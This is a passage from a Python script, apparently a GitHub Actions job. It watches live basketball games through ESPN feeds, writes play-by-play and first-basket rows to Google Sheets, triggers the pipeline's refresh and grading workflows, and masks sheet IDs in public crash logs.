    # A dry run reports the dispatches a real run would send IF it has the
    # token, whether or not the dry run was handed it (the workflow's
    # dry-run step is not). A real run without the token sends none.
    can_dispatch = bool(dispatch_token) or dry_run
    dispatch_ws = get_or_create_tab(spreadsheet, DISPATCH_LOG_SHEET_NAME, DISPATCH_LOG_HEADER, dry_run)
    dispatched_event_ids = {r[0] for r in data_rows(dispatch_ws) if r}

    grading_dispatch_ws = get_or_create_tab(spreadsheet, GRADING_DISPATCH_LOG_SHEET_NAME, DISPATCH_LOG_HEADER, dry_run)
    grading_dispatched_event_ids = {r[0] for r in data_rows(grading_dispatch_ws) if r}

    updates = {}  # event_id -> new_rows, only for events actually re-fetched
    fb_new_rows = []  # newly-identified first baskets this run
    fb_corrections = {}  # event_id -> first basket that replaces a saved row's
    grade_ready = []  # events whose opening just became fully decided
    today_str = datetime.now(LOCAL_TZ).strftime("%Y-%m-%d")
    now_str = datetime.now(LOCAL_TZ).strftime("%Y-%m-%d %H:%M:%S")

    # Today's real games that have tipped off, in scoreboard order.
    games = []
    for event in events:
        state = event["status"]["type"]["state"]
        if state == "pre":
            continue  # hasn't tipped off yet, nothing to fetch

        season_slug = event.get("season", {}).get("slug", "unknown")
        if season_slug != "regular-season":
            continue

        competitors = event["competitions"][0]["competitors"]
        team_names = {c["team"]["displayName"] for c in competitors}
        if not team_names.issubset(league.real_teams):
            continue

        home_c = next(c for c in competitors if c["homeAway"] == "home")["team"]
        away_c = next(c for c in competitors if c["homeAway"] == "away")["team"]
        home = get_abbr(home_c["displayName"], home_c.get("abbreviation", ""))
        away = get_abbr(away_c["displayName"], away_c.get("abbreviation", ""))
        games.append((event, event["id"], f"{away} @ {home}", state))

    # The clock window assumes no regular-season game is under way outside
    # it. One that is means the window's edges are wrong for this league:
    # its plays wait for the window (or the morning job), so say so loudly.
    seen_at = utc_now()
    if games and not league.pbp_write_window.contains(seen_at):
        names = ", ".join(f"{m} ({state})" for _, _, m, state in games)
        print(f"::error::{league.name}: started regular-season game(s) seen at {seen_at:%H:%M} UTC, "
              f"outside this watcher's window for '{PBP_SHEET_NAME}' ({league.pbp_write_window}): "
              f"{names}. Their plays are not written until the window opens. Move the window's "
              f"edges in BOTH repositories (leagues.py here, bball-bots' morning job).")

    # The post-tip refresh: ONE dispatch per poll, covering every game that
    # is a few minutes into Q1 and has not had one. It used to be one per
    # game. The pipeline's intraday workflow refreshes the whole league (and
    # spends odds credits) whichever game asked, and has no concurrency
    # group -- so five NBA games tipping at 7:00 started five identical runs
    # within seconds, racing on the same tabs.
    post_tip = [(event_id, matchup) for event, event_id, matchup, _ in games
                if can_dispatch and event_id not in dispatched_event_ids
                and is_a_few_minutes_into_first_quarter(event)]
    if post_tip:
        names = ", ".join(m for _, m in post_tip)
        post_tip_rows = [[event_id, today_str, matchup, now_str] for event_id, matchup in post_tip]
        if dry_run:
            print(f"  DRY RUN: {names}: a few minutes into Q1 -- would dispatch "
                  f"{MAIN_PIPELINE_INTRADAY_WORKFLOW} once and log {len(post_tip_rows)} row(s) "
                  f"to '{DISPATCH_LOG_SHEET_NAME}':")
            for row in post_tip_rows:
                print(f"    {row}")
        else:
            print(f"  {names}: a few minutes into Q1 -- triggering an early intraday pipeline refresh...")
            if trigger_main_pipeline_workflow(dispatch_token, MAIN_PIPELINE_INTRADAY_WORKFLOW):
                # Log immediately, before doing anything else that could fail --
                # otherwise a later exception this run leaves the dispatch fired
                # but unrecorded, and the next run fires it again.
                dispatch_ws.append_rows(typed_as_text(post_tip_rows), value_input_option="USER_ENTERED")
                dispatched_event_ids.update(event_id for event_id, _ in post_tip)
                print("    Triggered and logged.")
            else:
                print("    Dispatch failed -- will retry next run.")

    for event, event_id, matchup, state in games:
        rows_for_event = [r for r in existing_rows if r and r[0] == event_id]
        captured = bool(rows_for_event) and event_already_captured(rows_for_event)
        # Done: both teams' first scores are on the sheet, the first-basket
        # row is written, and the game is past period 1, so nothing ESPN
        # enters or corrects later can change either tab. Anything less is
        # fetched again: in period 1 a late entry or a correction can still
        # move the opening, and a missing first-basket row (a failed athlete
        # lookup, a first score with no scorer yet) is retried every poll.
        if captured and event_id in fb_known_event_ids and not in_period_one(event):
            # If its grading dispatch never went out (it failed, or this
            # game was captured before live grading existed), fire it now.
            # The plays are already on the sheet.
            if can_dispatch and event_id not in grading_dispatched_event_ids:
                grade_ready.append((event_id, matchup))
            continue

        print(f"  Fetching {matchup} (event {event_id}, status: {state})...")
        keeping = " -- keeping what the sheet has" if rows_for_event else ""
        try:
            plays, fully_captured, first_basket = fetch_game_data(event_id)
        except UntrustedFeed as e:
            print(f"    Feed rejected, will retry next poll{keeping}: {e}")
            continue
        except Exception as e:
            print(f"    Could not fetch{keeping}: {e}")
            continue

        if first_basket:
            fb_cells = [first_basket["name"], first_basket["athlete_id"], first_basket["team"],
                        first_basket["position"], first_basket["method"], first_basket["period"],
                        first_basket["clock"]]
            if event_id not in fb_known_event_ids:
                fb_new_rows.append([event_id, today_str, matchup, *fb_cells, now_str])
                fb_known_event_ids.add(event_id)
                print(f"    First basket: {first_basket['name']} ({first_basket['team']}) -- {first_basket['method']}")
            elif event_id in fb_saved and not same_first_basket(fb_saved[event_id][3:10], fb_cells):
                fb_corrections[event_id] = fb_cells
                old_name = fb_saved[event_id][3] if len(fb_saved[event_id]) > 3 else ""
                print(f"    First basket corrected: {old_name} -> {first_basket['name']} "
                      f"({first_basket['team']}, {first_basket['clock']})")
        elif fully_captured and event_id not in fb_known_event_ids:
            print("    First basket not resolved yet -- will retry next poll.")

        if not plays and not fully_captured:
            # Never replaces saved rows: an empty answer is not a correction.
            print(f"    Nothing capturable yet -- will retry next run{keeping}.")
            continue

        new_rows = [[event_id, today_str, matchup, *p] for p in plays]
        status_note = "both teams scored, fully captured" if fully_captured else "still waiting on one team, will refine next run"
        width = len(PBP_HEADER)
        if len(new_rows) == len(rows_for_event) and all(
                same_cells(new, old, width) for new, old in zip(new_rows, rows_for_event)):
            print(f"    Unchanged: {len(new_rows)} play(s) as saved -- {status_note}.")
        else:
            updates[event_id] = new_rows
            print(f"    Captured {len(new_rows)} play(s) -- {status_note}.")

        # Both teams have scored and the first basket is on the sheet (or
        # written this poll), so FB and both FTs are settled for this game.
        # Queue a grading dispatch -- but don't fire it here: the rows it
        # needs are only written at the end of this run, and dispatching
        # first would race the grader against data that isn't there yet.
        if (fully_captured and event_id in fb_known_event_ids
                and can_dispatch and event_id not in grading_dispatched_event_ids):
            grade_ready.append((event_id, matchup))

    if fb_new_rows and dry_run:
        print(f"DRY RUN: would append {len(fb_new_rows)} row(s) to '{FB_SHEET_NAME}':")
        for row in fb_new_rows:
            print(f"    {row}")
    elif fb_new_rows:
        print(f"Writing Live First Basket: {len(fb_new_rows)} new game(s).")
        fb_ws.append_rows(typed_as_text(fb_new_rows), value_input_option="USER_ENTERED")

    # A first basket that changed (a score ESPN entered late, a correction)
    # replaces Player..Clock in the game's ONE row, in place. Event ID,
    # Date, Matchup and Captured At stay as first written: the row is the
    # same game's record, never a second row for it.
    if fb_corrections and dry_run:
        print(f"DRY RUN: would correct {len(fb_corrections)} row(s) in '{FB_SHEET_NAME}':")
        for event_id, cells in fb_corrections.items():
            print(f"    {event_id}: {cells}")
    elif fb_corrections:
        current_fb = data_rows(fb_ws)
        for event_id, cells in fb_corrections.items():
            index = next((n for n, r in enumerate(current_fb) if r and r[0] == event_id), None)
            if index is None:
                print(f"    First-basket row for {event_id} is no longer on '{FB_SHEET_NAME}' -- "
                      f"not correcting it.")
                continue
            sheet_row = index + 2  # the header is row 1
            print(f"Correcting Live First Basket row {sheet_row} ({event_id}).")
            # Player..Clock (D:J) only. Event ID, Date, Matchup and Captured
            # At are not sent, so Sheets does not re-type them (a USER_ENTERED
            # date read back as text and written again could change).
            fb_ws.update(range_name=f"D{sheet_row}:J{sheet_row}",
                         values=typed_as_text([["" if c is None else c for c in cells]]),
                         value_input_option="USER_ENTERED")

    pbp_write_skipped = False
    not_written = set()  # games this poll meant to write and did not
    if updates:
        not_written = write_play_by_play(league, spreadsheet, pbp_ws, updates, dry_run)
        pbp_write_skipped = bool(not_written)
    if not updates:
        print("No new plays to write.")

    # The rows of the games this poll was to write are NOT on the sheet when
    # the window stopped the write, so their grading waits for the poll
    # that writes them. Games already on the sheet are still dispatched.
    if pbp_write_skipped:
        grade_ready = [(event_id, matchup) for event_id, matchup in grade_ready if event_id not in not_written]

    # Only now that the plays are actually on the sheet is it safe to ask
    # the main pipeline to grade off them. One dispatch covers every game
    # that became decided this run -- the grader scans all pending picks,
    # so firing it once per run is enough no matter how many games landed.
    if grade_ready:
        names = ", ".join(m for _, m in grade_ready)
        grading_rows = [[event_id, today_str, matchup, now_str] for event_id, matchup in grade_ready]
        if dry_run:
            print(f"DRY RUN: opening decided for {names} -- would dispatch {MAIN_PIPELINE_GRADING_WORKFLOW} "
                  f"and log {len(grading_rows)} row(s) to '{GRADING_DISPATCH_LOG_SHEET_NAME}':")
            for row in grading_rows:
                print(f"    {row}")
        else:
            print(f"Opening decided for {names} -- triggering live grading...")
            if trigger_main_pipeline_workflow(dispatch_token, MAIN_PIPELINE_GRADING_WORKFLOW):
                grading_dispatch_ws.append_rows(typed_as_text(grading_rows), value_input_option="USER_ENTERED")
                print("    Triggered and logged.")
            else:
                print("    Grading dispatch failed -- will retry next run "
                      "(the scheduled live-grading run is the backstop).")

    print("Done.")


def run():
    """main(), with every sheet ID kept out of a crash's traceback.

    This repo's Actions logs are public. A Sheets error names the request's
    URL, and the URL holds the sheet ID. An ID that came from a secret is
    masked by GitHub only when it is printed exactly as stored; this does
    not depend on that. The exit code is 1, as an uncaught error's always was."""
    try:
        main()
    except Exception:
        text = traceback.format_exc()
        for league in (LEAGUE, *leagues.ALL):
            if league.spreadsheet_id:
                text = text.replace(league.spreadsheet_id, "<sheet>")
        sys.stderr.write(text)
        raise SystemExit(1)


if __name__ == "__main__":
    run()
